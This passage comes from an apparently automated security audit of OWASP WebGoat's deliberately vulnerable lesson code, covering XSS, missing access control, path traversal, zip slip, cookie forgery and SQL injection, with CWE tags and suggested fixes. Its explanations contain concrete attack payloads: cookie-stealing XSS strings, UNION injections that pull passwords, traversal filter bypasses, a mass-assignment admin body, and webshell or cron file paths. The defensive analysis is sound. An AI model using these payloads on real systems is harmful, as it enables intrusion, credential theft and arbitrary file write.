- **Explanation**: The attacker-controlled `username` request parameter is only filtered for the literal substrings `<p>` and `<div>` and is then echoed back verbatim in the `AttackResult` output, which the lesson UI renders as HTML (the code itself injects `<br/>` markup, confirming HTML rendering of the value). A blocklist of two tags is trivially bypassed, e.g. `username=<img src=x onerror=alert(document.cookie)>` or `<svg/onload=alert(1)>`, none of which contain `<p>` or `<div>`. The payload is reflected in the response and executed in the victim's browser in the context of the WebGoat origin, allowing script execution, session/token theft, or CSRF-style actions against the authenticated user. The fix is to HTML-encode the value (or return it as plain text) before including it in the output rather than relying on a tag blocklist.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Sensitive password hash exposed through unrestricted public getter
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:18`
- **CWE**: CWE-200 / CWE-862 (Missing Authorization)
- **Evidence**:
```
  private String userHash;
...
      this.userHash = genUserHash(user.getUsername(), user.getPassword(), passwordSalt);
```
- **Explanation**: `DisplayUser` is the DTO returned to callers of the missing-access-control endpoint. Because the class is annotated with Lombok `@Getter`, a public `getUserHash()` accessor (and `isAdmin()`) is generated for every instance. The class performs no authorization check of its own — it is constructed from any `User` plus the server-side `passwordSalt` and the resulting object is serialized back to the client. Any authenticated (or even unauthenticated) user who can reach the endpoint therefore receives the salted password hash of arbitrary accounts, including administrators. A leaked hash enables offline cracking (see the weak KDF below) and constitutes disclosure of authentication material (CWE-200), while the absence of any role check inside the object that carries the `admin` flag is the classic missing-access-control flaw (CWE-862).

### [MEDIUM] Password hashing with a single unsalted-iteration SHA-256 digest (no key stretching)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```
    protected String genUserHash(String username, String password, String passwordSalt)
        throws Exception {
      MessageDigest md = MessageDigest.getInstance("SHA-256");
      // salting is good, but static & too predictable ... short too for a salt
      String salted = password + passwordSalt + username;
      byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
      return Base64.getEncoder().encodeToString(hash);
    }
```
- **Explanation**: The password is protected with one fast, general-purpose SHA-256 invocation. SHA-256 is designed to be fast on GPUs (billions of hashes/second), so an attacker who obtains the hash — trivially possible here via the exposure above — can brute-force or dictionary-attack the password at extremely high speed. There is no iteration count/work factor (bcrypt, scrypt, Argon2, PBKDF2), so the hash offers no resistance to offline cracking. Additionally the "salt" is a static, predictable, short value concatenated in a fixed order (`password + passwordSalt + username`), meaning identical passwords across accounts share the same hash input and the salt provides no per-user randomization against precomputation/rainbow attacks. The correct fix is a slow, memory-hard KDF with a random per-user salt.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded password salts embedded in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
  public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
  public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The salts used to derive/stored password hashes for the lesson accounts are published as `public static final` constants in the repository. Because the salt is not a secret stored in a protected configuration store, anyone with read access to the source (or to the compiled artifact, since the value is in the class file) can reproduce the exact hash derivation for any user account, including the administrative account, and then perform offline dictionary/brute-force attacks against the resulting hash without any further access to the system. The values are also weak, fixed, and reused across every deployment of the application, so hashes derived for one environment are transferable to another. Mitigation: keep per-user salts random, generated at account-creation time, and stored alongside the password hash in the database (or in a secret manager), never as source-code constants. Note: this is intentionally insecure teaching code for the WebGoat "Missing Function Access Control" lesson, but the pattern should not be carried into production code.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level access control on user creation allows privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862 (Missing Authorization) / CWE-269 (Improper Privilege Management)
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
```
- **Explanation**: The `addUser` handler performs no authentication/authorization check of the caller and no validation of the deserialized `User` object. Any authenticated (or even anonymous, depending on the global security config) user can POST a JSON body such as `{"username":"attacker","password":"pass","role":"ADMIN","admin":true}` to `/access-control/users` and have it persisted verbatim by `userRepository.save(newUser)`. Because the request body is bound directly to the persistence entity, the attacker controls all fields including the role/admin flag (mass assignment), so they can create an account with administrative privileges and then use it against the properly protected `access-control/users-admin-fix` endpoint (which checks `currentUser.isAdmin()`), obtaining the full user list and any admin-only functionality. The endpoint also swallows persistence errors and returns `null` with HTTP 200, hiding failed exploitation attempts from the client and from monitoring.

### [MEDIUM] Missing function-level access control exposes all user accounts
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33`
- **CWE**: CWE-862 (Missing Authorization) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
  @GetMapping(path = {"access-control/users"})
  public ModelAndView listUsers() {

    ModelAndView model = new ModelAndView();
    model.setViewName("list_users");
    List<User> allUsers = userRepository.findAllUsers();
    model.addObject("numUsers", allUsers.size());
    // add display user objects in place of direct users
    List<DisplayUser> displayUsers = new ArrayList<>();
    for (User user : allUsers) {
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
    }
    model.addObject("allUsers", displayUsers);

    return model;
  }
```
- **Explanation**: The `listUsers` and `usersService` (`GET /access-control/users`, `consumes = application/json`) handlers return the complete user directory to any requester with no ownership or role check, in contrast with the sibling `usersFixed` handler that explicitly verifies `currentUser.isAdmin()`. This is an insecure direct object reference / missing function-level authorization flaw: any low-privileged user (or unauthenticated requester, depending on filter configuration) can enumerate every account in the system, including usernames and password material rendered through `DisplayUser`, enabling credential-stuffing, targeted password cracking, and phishing against privileged accounts. The data returned by this endpoint is also the reconnaissance needed for the privilege-escalation issue above.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Unvalidated user input in redirect target enables open redirect
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/OpenRedirect/realRedirect")
    public ModelAndView real(@RequestParam("url") String url) {
      // Intentionally vulnerable: no validation
      return new ModelAndView("redirect:" + url);
    }
```
- **Explanation**: The `url` request parameter is concatenated directly into the `redirect:` view name with no scheme/host allow-listing, no check that the target is relative, and no rejection of protocol-relative URLs. An attacker can craft a link such as `https://host/OpenRedirect/realRedirect?url=https://evil.example/phish` (or `//evil.example/phish`) and the server will issue an HTTP 302 `Location` header pointing at the attacker-controlled site. Victims following the trusted-domain link are silently redirected to a phishing page, enabling credential harvesting and OAuth/token theft flows that rely on the initial trusted domain. Additionally, because the value is not constrained, values such as `javascript:alert(1)` or internal paths can be injected, allowing redirection to unintended internal endpoints or script execution in some client contexts. The fix is to validate the parameter against an allow-list of permitted destinations (or restrict it to relative paths on the same origin) before constructing the redirect view.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path traversal via unvalidated `fullName` parameter used to build the upload target path
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:41`
- **CWE**: CWE-22
- **Evidence**:
```java
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
      return super.execute(file, fullName, username);
    }
```
- **Explanation**: The `fullName` request parameter is taken directly from the client and handed to `ProfileUploadBase.execute(...)`, which uses it as the file name component of the destination path (`Paths.get(webGoatHomeDirectory, "path-traversal", username, fullName)`) before writing the uploaded bytes. No canonicalization, allow-listing, or rejection of `../` sequences is performed anywhere in this request-handling path. An authenticated attacker can therefore submit `fullName=../../../../../../tmp/evil.jsp` (or an absolute path such as `/etc/cron.d/x`) and have the uploaded content written outside the intended `path-traversal/<username>` directory, i.e. arbitrary file write on the server. Depending on the deployment this can lead to remote code execution (e.g. dropping a JSP/WAR into a web root), overwriting configuration or startup files, or planting a webshell. The parameter should be reduced to its file name (`Paths.get(fullName).getFileName()`), validated against an allow-list of extensions, and the resolved path verified to stay inside the intended base directory before writing.

### [MEDIUM] Unrestricted file upload (no type/extension/content validation, `consumes = ALL_VALUE`)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:34`
- **CWE**: CWE-434
- **Evidence**:
```java
    @PostMapping(
        value = "/PathTraversal/profile-upload",
        consumes = ALL_VALUE,
        produces = APPLICATION_JSON_VALUE)
    @ResponseBody
    public AttackResult uploadFileHandler(
        @RequestParam("uploadedFile") MultipartFile file,
```
- **Explanation**: The endpoint accepts any content type and any file, with no check on the uploaded file's name, extension, MIME type, or magic bytes, and no size limit. Combined with the path traversal above, an attacker can upload executable content (JSP, HTML with script, or a polyglot) under a chosen name and location. Even without traversal, storing attacker-controlled HTML/SVG in a location served by the application creates a stored-XSS vector. The handler should restrict the accepted content types, enforce a maximum size, and validate the file name/extension against an allow-list.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in profile upload allows arbitrary file write/overwrite
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);

if (attemptWasMade(uploadDirectory, uploadedFile)) {
  return solvedIt(uploadedFile);
}
```
- **Explanation**: `fullName` is taken directly from the client-supplied multipart form field and is concatenated into a `File` path without any normalization, canonicalization, or containment check against `uploadDirectory`. A value such as `../../../../../../etc/cron.d/pwn` or `../../../../tmp/webshell.jsp` makes `new File(uploadDirectory, fullName)` resolve outside the intended per-user upload directory, and the subsequent `createNewFile()` + `FileCopyUtils.copy()` writes attacker-controlled content to that location with the privileges of the application process. The only check performed (`attemptWasMade`, line 78-83) runs *after* the write already happened and merely compares canonical parent paths to decide whether to report success/failure — it does not prevent, roll back, or even delete the out-of-bounds file. Impact: arbitrary file creation/overwrite on the host filesystem (e.g. planting executable scripts, overwriting application configuration or JSP/WAR resources), which typically leads to remote code execution. The fix is to canonicalize the resolved target and verify it is a descendant of the canonical upload directory (and to strip any path separators from the client filename) *before* writing.

### [MEDIUM] Unvalidated username used to build and recursively delete a filesystem path
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: `username` is concatenated into the path used for the upload directory. If the username can be influenced by the client (e.g. via a "change username"/registration form in the same application), a value containing `../` sequences makes `uploadDirectory` resolve outside `webGoatHomeDirectory`. `FileSystemUtils.deleteRecursively(uploadDirectory)` then recursively deletes whatever directory the crafted path points at, and `Files.createDirectories()` recreates it — an arbitrary directory deletion/creation primitive that can destroy application data or configuration. Additionally, the same unvalidated `username` is used in `getProfilePictureAsBase64` (line 103) to read and base64-encode files from an attacker-chosen directory, exposing arbitrary file contents to the client. Both paths should be canonicalized and validated to remain under `webGoatHomeDirectory`.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization allows directory escape (single-pass `../` stripping)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
    public AttackResult uploadFileHandler(
        @RequestParam("uploadedFileFix") MultipartFile file,
        @RequestParam(value = "fullNameFix", required = false) String fullName,
        @CurrentUsername String username) {
      return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
    }
```
- **Explanation**: The only defense against path traversal in the attacker-controlled `fullNameFix` parameter is a single, non-recursive `String.replace("../", "")`. This is trivially bypassed because the replacement is not applied repeatedly: the payload `....//` contains the substring `../` at offset 2, so after one pass it becomes `../`. Likewise `..././` → `../`, and `....//....//etc/passwd` collapses to `../../etc/passwd`. The stripped value is then passed to `super.execute(...)`, which (per the base class contract of this lesson) concatenates it into the target file path, so the uploaded file is written outside the intended upload directory (e.g. into `webgoat.server.directory` or any writable location reachable by traversal), allowing arbitrary file write/overwrite and potential remote code execution if a file lands in an executable/web-accessible location. Additionally, absolute paths (e.g. `/etc/cron.d/x` or `C:\...`) are not rejected at all, since the filter only targets the literal `../` sequence. A correct fix must canonicalize the resolved path and verify it remains within the intended base directory (e.g. `Paths.get(base).resolve(name).normalize().startsWith(base)`), rather than performing substring removal.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in `id` parameter allows arbitrary file read (filter bypass via URL encoding)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93`
- **CWE**: CWE-22
- **Evidence**:
```java
 93:    var queryParams = request.getQueryString();
 94:    if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
 95:      return ResponseEntity.badRequest()
 96:          .body("Illegal characters are not allowed in the query params");
 97:    }
 98:    try {
 99:      var id = request.getParameter("id");
100:      var catPicture =
101:          new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The only sanitization is a naive check of the *raw* query string for the literal substrings `..` and `/`. The value actually used to build the path comes from `request.getParameter("id")`, which is percent-decoded by the servlet container. An attacker can therefore send `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret` — the raw query string contains neither `..` nor `/`, so the filter is bypassed, while `getParameter()` decodes it to `../../path-traversal-secret` and `new File(catPicturesDirectory, ...)` resolves outside the intended `cats` directory. The subsequent guard on line 103 only inspects `catPicture.getName()` (the final path element), so the traversal target `path-traversal-secret.jpg` is happily returned to the client, and any file whose name ends in `.jpg` elsewhere on the filesystem can be exfiltrated (base64-encoded in the response body). The same trick works with encoded backslashes on Windows (`%5c`) or with `..%2f` mixed forms. Impact: arbitrary file read on the server (disclosure of secrets, source code, configuration files) limited only by the appended `.jpg` suffix.

### [LOW] Uncontrolled directory listing disclosure on 404 response
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114`
- **CWE**: CWE-548
- **Evidence**:
```java
114:        return ResponseEntity.status(HttpStatus.NOT_FOUND)
115:            .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
116:            .body(
117:                StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
118:                    .getBytes());
```
- **Explanation**: When the requested picture does not exist, the handler returns the raw contents of the parent directory via `listFiles()`, and the `Location` header echoes the attacker-controlled file name. Any user able to request a non-existent `id` (e.g. `id=doesnotexist`) receives the names of all files in the upload directory, aiding reconnaissance for the traversal attack above. The directory listing should be suppressed and the error response should not reflect user input.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip arbitrary file overwrite via unvalidated archive entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```java
ZipFile zip = new ZipFile(uploadedZipFile.toFile());
Enumeration<? extends ZipEntry> entries = zip.entries();
while (entries.hasMoreElements()) {
  ZipEntry e = entries.nextElement();
  File f = new File(tmpZipDirectory.toFile(), e.getName());
  InputStream is = zip.getInputStream(e);
  Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
}
```
- **Explanation**: The entry name (`e.getName()`) is used verbatim to build the destination path and is never canonicalized nor checked to remain inside the extraction directory. A crafted archive containing an entry named `../../../../../../etc/cron.d/evil` (or `..\..\webapps\ROOT\shell.jsp` on Windows) causes `new File(tmpZipDirectory, e.getName())` to resolve outside the temp directory, and `Files.copy(..., REPLACE_EXISTING)` writes attacker-controlled content to that arbitrary location with the privileges of the application process. The only check performed on the upload is the `.zip` extension, so any authenticated user can overwrite arbitrary files writable by the server (web root, configuration, startup scripts), leading to remote code execution. The fix is to resolve the target path and verify it starts with the extraction directory (e.g. `Path target = tmpZipDirectory.resolve(e.getName()).normalize(); if (!target.startsWith(tmpZipDirectory)) throw ...`), or to use a library that performs Zip Slip protection.

### [MEDIUM] Path traversal through attacker-controlled upload filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is client-supplied and only checked for a `.zip` suffix; it is never sanitized for path separators or `..` sequences. A multipart request with `filename="../../../../tmp/evil.zip"` makes `resolve()` produce a path outside the temporary directory, so the uploaded archive is written to an arbitrary location on disk (overwriting existing files), and the subsequent `new ZipFile(uploadedZipFile.toFile())` then processes that arbitrary file. This is a second, independent traversal vector that should be fixed by using only the base name of the client filename (e.g. `Paths.get(file.getOriginalFilename()).getFileName()`) or a server-generated name.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication cookie has no integrity protection (forgeable auth token)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:73`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
String newCookieValue = EncDec.encode(lowerCasedUsername);
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
```
and
```java
cookieUsername = EncDec.decode(cookieValue).toLowerCase();
...
if (users.containsKey(cookieUsername)) {
  if (cookieUsername.equals(ATTACK_USERNAME)) {
    return success(this).build();
  }
```
- **Explanation**: The value stored in the `spoof_auth` cookie is only a reversible encoding (Base64) of the username — there is no HMAC, signature, server-side session identifier, or nonce. Anyone who can read or guess the encoding (it is trivially decodable, and the value is even echoed back to the client in the `COOKIE_INFO` output) can craft `spoof_auth=base64("tom")` and be authenticated as any user, including privileged accounts such as `admin`. The server performs no server-side validation of the token against a session store, so authentication is entirely client-controlled (CWE-287 improper authentication). The `Secure` flag only protects the cookie in transit; it provides no authenticity guarantee.

### [MEDIUM] Authentication cookie missing HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
```
- **Explanation**: The session/authentication cookie is created without `newCookie.setHttpOnly(true)` and without a `SameSite` attribute. Because the cookie value is readable from JavaScript, any XSS elsewhere in the application (or a malicious script injected into the page) can read `document.cookie` and exfiltrate the credential, then replay it to impersonate the user. Combined with the missing integrity protection above, the stolen value is directly usable for account takeover.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Reversible "encoding" with a static salt allows cookie values to be forged (spoofing / broken access control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:16`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);

  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }
```
- **Explanation**: The scheme applied to the cookie value is fully deterministic and reversible: `base64Decode → hexDecode → reverse → strip the last 10 characters (SALT)`. The "salt" is a single random string generated once per JVM start and is *not* a secret per value or per user — it is appended in the clear at the end of the plaintext before the reversible transformations, so an attacker who obtains one legitimate cookie (or who simply reads the class/observes the algorithm) recovers the salt and can generate an arbitrary cookie value offline, e.g. `role=admin`, `user=admin`, `authenticated=true`. No MAC/signature/HMAC is used, so the server has no way to detect tampering. Additionally `value.toLowerCase()` destroys case information, so distinct values may collide. The result is that any authorization decision based on this cookie can be bypassed by forging the cookie (privilege escalation / authentication bypass). The correct fix is to protect the cookie with a keyed MAC (e.g. HMAC-SHA256) or use the servlet container's signed/encrypted session mechanism.

### [LOW] Unchecked exceptions on malformed input cause unhandled errors (potential denial of service)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:36`
- **CWE**: CWE-248 (Uncaught Exception)
- **Evidence**:
```java
    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
```
- **Explanation**: `decode()` performs no validation of the attacker-supplied cookie. `Base64.getDecoder().decode()` throws `IllegalArgumentException` on non-base64 input, `Hex.decode()` throws `IllegalArgumentException` on non-hex characters, and `substring(0, decoded.length() - SALT.length())` throws `StringIndexOutOfBoundsException` when the decoded payload is shorter than the 10-character salt (e.g. a cookie containing just `"AA=="`). Since the cookie value is fully client-controlled, a remote unauthenticated attacker can send a malformed cookie and trigger an unhandled exception in the request path, producing a 500 error for that request and polluting logs. The value should be validated/guarded (length checks, try/catch) before use.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string concatenation of user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

return executeSqlInjection(connection, query, usedUnion);
```
```java
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL statement without any parameterization or escaping, and the resulting string is executed with `Statement.executeQuery()`. An attacker can terminate the quoted literal and inject arbitrary SQL, e.g. `Smith' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --`, which is exactly the answer documented in the source comment on line 46-47. This allows extraction of arbitrary data from the database (usernames, passwords, cookies), and depending on the JDBC driver/database permissions, modification or deletion of data, or error-based/boolean-based blind injection. The `unionQueryChecker` regex on line 65 is only used to tailor the feedback message and provides no protection. The same tainted `query` string is also echoed back into the response output (lines 59, 77, 90, 105, 112), reflecting attacker-controlled content into the response body, which may additionally be rendered as HTML by the client.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
    protected AttackResult injectableQueryAvailability(String action) {
      StringBuilder output = new StringBuilder();
      String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
```
```java
          ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into a SQL statement and executed with `Statement.executeQuery()` (no `PreparedStatement`/parameter binding). An attacker can send `action_string=' OR '1'='1` (or a UNION-based payload such as `' UNION SELECT ... --`) to break out of the `LIKE '%...%'` literal and manipulate the query, allowing arbitrary read of database contents (e.g. tables containing credentials/flags), and in databases permitting stacked/multi-statement execution, arbitrary write or DDL. The endpoint is reachable unauthenticated-by-design via `POST /SqlInjection/attack10`. Note this is the intentional teaching focus of the lesson, but the code as shipped remains an injectable sink.

### [MEDIUM] Reflected XSS through database error message echoed into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:78`
- **CWE**: CWE-79
- **Evidence**:
```java
          if (tableExists(connection)) {
            return failed(this)
                .output(
                    "<span class='feedback-negative'>"
                        + e.getMessage()
                        + "</span><br>"
                        + output.toString())
                .build();
```
```java
      } catch (Exception e) {
        return failed(this)
            .output("<span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The raw JDBC exception message is concatenated into an HTML fragment that is returned as the response body. The SQL engine (H2/PostgreSQL) typically includes the offending statement text — which contains the attacker-supplied `action_string` — in the error message. Submitting a payload such as `action_string=<script>alert(document.cookie)</script>` therefore causes the script to be echoed unescaped into the HTML response and executed in the victim's browser (session/cookie theft, CSRF-token exfiltration, actions on behalf of the user). The same pattern exists in the outer `catch (Exception e)` block at line 91. Output should be HTML-escaped before embedding error text.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation of `userid` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
...
PreparedStatement query =
    connection.prepareStatement(
        queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
```
- **Explanation**: The `userid` request parameter (`accountName`) is concatenated directly into the SQL statement while only `login_count` is bound as a parameter. An attacker can submit a `userid` value such as `0 UNION SELECT 1,2,3,4,5,6,7 FROM user_data--` (or `0 OR 1=1--`) to alter the query logic, bypass the `Login_Count` restriction, and read arbitrary data from the database (other users' rows, credentials, or any other table reachable by the DB account) via the `UNION`-based injection that the lesson's success check (`results.getRow() >= 6`) explicitly rewards. The parameter should be bound with `query.setString(2, accountName)` instead of concatenated.

### [MEDIUM] Reflected XSS through unescaped user input echoed into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:82`
- **CWE**: CWE-79
- **Evidence**:
```java
return success(this)
    .feedback("sql-injection.5b.success")
    .output("Your query was: " + queryString.replace("?", login_count))
    .feedbackArgs(output.toString())
    .build();
```
and likewise at lines 90, 97, 104:
```java
.output(
    output.toString()
        + "<br> Your query was: "
        + queryString.replace("?", login_count))
```
- **Explanation**: The raw `userid` value is embedded in the response body, which is rendered as HTML by the browser, without any HTML-encoding. A request such as `POST /SqlInjection/assignment5b` with `userid=<script>alert(document.cookie)</script>&login_count=1` causes the attacker-controlled script to be reflected and executed in the victim's browser context, enabling session hijacking, CSRF-token theft, or phishing. The output should be HTML-escaped (e.g. via a sanitizer/encoder) before being placed in the response.

### [LOW] Raw database exception messages disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:104`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException sqle) {

  return failed(this)
      .output(
          sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
      .build();
}
```
- **Explanation**: SQL driver exception messages (including table/column names, SQL fragments and DBMS version details) are returned verbatim to the client. Combined with the injectable `userid` parameter, an attacker can use error-based injection to extract data and schema information, and the leaked internals aid further attacks against the backing database.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection via unsanitized string concatenation in query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
...
          ResultSet results = statement.executeQuery(query);
```
- **Explanation**: Both `name` and `auth_tan` are taken directly from the HTTP request (`@RequestParam`) and concatenated into a SQL statement executed with `Statement.executeQuery()`. No parameterization, escaping or validation is applied. An attacker can break out of the string literal (e.g. `name = ' OR '1'='1` or a UNION-based payload) and control the query, reading arbitrary data from the database (the whole `employees` table, including `auth_tan`/credentials of other users) and potentially modifying data, since the statement is created with `CONCUR_UPDATABLE`. The result set is then rendered back to the client (see `generateTable`), turning the injection into a full data-exfiltration channel.

### [MEDIUM] Second-order SQL injection in the audit-log INSERT (insufficient quote neutralization)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:131`
- **CWE**: CWE-89
- **Evidence**:
```java
    public static void log(Connection connection, String action) {
      action = action.replace('\'', '"');
      ...
      String logQuery =
          "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

      try {
        Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
        statement.executeUpdate(logQuery);
```
- **Explanation**: The attacker-controlled query string is written into the `access_log` table with a hand-rolled "sanitization" that only swaps single quotes for double quotes. This is not a valid escaping mechanism: it does not handle backslash escapes (in MySQL-style modes a trailing `\` in the payload escapes the closing quote of the literal), and it does not remove other SQL metacharacters. Any dialect where `\` is an escape character, or where the double-quote substitution can be leveraged, allows the payload to terminate the string literal and append arbitrary SQL to the `INSERT` (e.g. additional rows or stacked statements). The correct fix is a prepared statement with bound parameters, not character replacement.

### [MEDIUM] Reflected XSS through unescaped SQL error messages and result rendering
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```java
        } catch (SQLException e) {
          return failed(this)
